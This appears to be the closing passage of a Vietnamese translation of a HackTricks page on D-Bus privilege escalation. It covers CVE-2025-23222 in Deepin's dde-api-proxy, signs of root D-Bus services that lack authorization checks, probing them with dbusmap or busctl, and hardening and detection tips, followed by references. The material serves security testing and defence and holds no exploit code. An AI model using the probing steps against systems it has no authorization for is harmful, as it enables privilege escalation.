| 2025 | CVE-2025-23222 | Deepin `dde-api-proxy` ≤ 1.0.19 | Một proxy tương thích chạy với quyền root chuyển tiếp yêu cầu đến các dịch vụ backend mà không bảo toàn ngữ cảnh bảo mật của bên gọi ban đầu, khiến backend tin rằng proxy có UID 0. | Hãy xem các dịch vụ D-Bus dạng **proxy / cầu nối / tương thích** là một nhóm lỗi riêng: nếu chúng chuyển tiếp các lệnh gọi có đặc quyền, hãy xác minh cách UID/ngữ cảnh Polkit của bên gọi được chuyển đến backend. |

Các dấu hiệu cần chú ý:
1. Dịch vụ chạy **với quyền root trên bus hệ thống**.
2. Hoặc là **không có bước kiểm tra quyền hạn**, hoặc bước kiểm tra được thực hiện với **đối tượng sai**.
3. Phương thức có thể truy cập cuối cùng sẽ thay đổi trạng thái hệ thống: cài đặt gói, thay đổi người dùng/nhóm, cấu hình bộ nạp khởi động, cập nhật hồ sơ thiết bị, ghi tệp hoặc thực thi lệnh trực tiếp.

Dùng `dbusmap --enable-probes` hoặc `busctl call` thủ công để xác nhận phương thức có thể truy cập hay không, sau đó kiểm tra XML chính sách của dịch vụ và các hành động Polkit để xác định **đối tượng nào** thực sự được kiểm tra quyền.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Các biện pháp tăng cường bảo mật và phát hiện nhanh

* Tìm các chính sách cho phép ghi bởi mọi người hoặc mở quyền *gửi/nhận*:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* Yêu cầu Polkit đối với các phương thức nguy hiểm – ngay cả proxy *root* cũng nên truyền PID của *bên gọi* cho `polkit_authority_check_authorization_sync()` thay vì PID của chính nó.
* Hạ quyền trong các trình trợ giúp chạy lâu dài (dùng `sd_pid_get_owner_uid()` để chuyển đổi không gian tên sau khi kết nối với bus).
* Nếu không thể gỡ bỏ một dịch vụ, ít nhất hãy *giới hạn phạm vi* dịch vụ vào một nhóm Unix chuyên biệt và hạn chế quyền truy cập trong chính sách XML của dịch vụ.
* Đội phòng thủ: ghi lại lưu lượng bus hệ thống bằng `busctl capture > /var/log/dbus_$(date +%F).pcapng` rồi nhập vào Wireshark để phát hiện bất thường.

---

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Nâng quyền qua D-Bus USBCreator trên Ubuntu Desktop](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: Dịch vụ D-Bus cho phép mọi người dùng không có đặc quyền cấu hình](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: Bỏ qua xác thực trong dịch vụ proxy D-Bus của Deepin (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus - Wikipedia](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap - “Nmap dành cho D-Bus”](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org - Tài liệu D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
